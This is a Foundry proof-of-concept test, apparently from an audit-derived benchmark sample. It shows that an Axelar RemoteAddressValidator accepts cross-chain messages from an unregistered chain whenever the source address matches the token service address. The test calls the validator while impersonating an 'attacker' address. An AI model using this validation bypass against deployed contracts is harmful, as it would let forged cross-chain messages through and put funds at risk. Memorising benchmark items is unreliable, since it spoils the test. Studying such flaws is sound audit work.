// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-07-axelar__M6
// Bug: RemoteAddressValidator.validateSender unconditionally returns true for interchainTokenServiceAddressHash regardless of sourceChain or remoteAddressHashes[sourceChain].
// Test: Calls validateSender for an untrusted chain (and a chain with a different trusted address), showing it still returns true for the ITS address.
pragma solidity ^0.8.9;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2023-07-axelar/M6_RemoteAddressValidator/RemoteAddressValidator.sol";

contract RemoteAddressValidatorPocTest is Test {
    RemoteAddressValidator public validator;
    address public itsAddress = address(0x1111111111111111111111111111111111111111);
    string public itsAddressStr = "0x1111111111111111111111111111111111111111";
    address public attacker = address(0xBAD);

    function setUp() public {
        validator = new RemoteAddressValidator(itsAddress);
    }

    function test_validateSender_acceptsUntrustedChainWithITSAddress() public {
        // Untrusted chain has no registered remote address (hash is 0)
        assertEq(validator.remoteAddressHashes("untrusted-chain"), bytes32(0));

        // Even if called by an arbitrary/untrusted relayer/caller for an unregistered chain,
        // validateSender returns true simply because sourceAddress matches interchainTokenServiceAddressHash.
        vm.prank(attacker);
        bool validUntrusted = validator.validateSender("untrusted-chain", itsAddressStr);
        assertTrue(validUntrusted);
    }
}
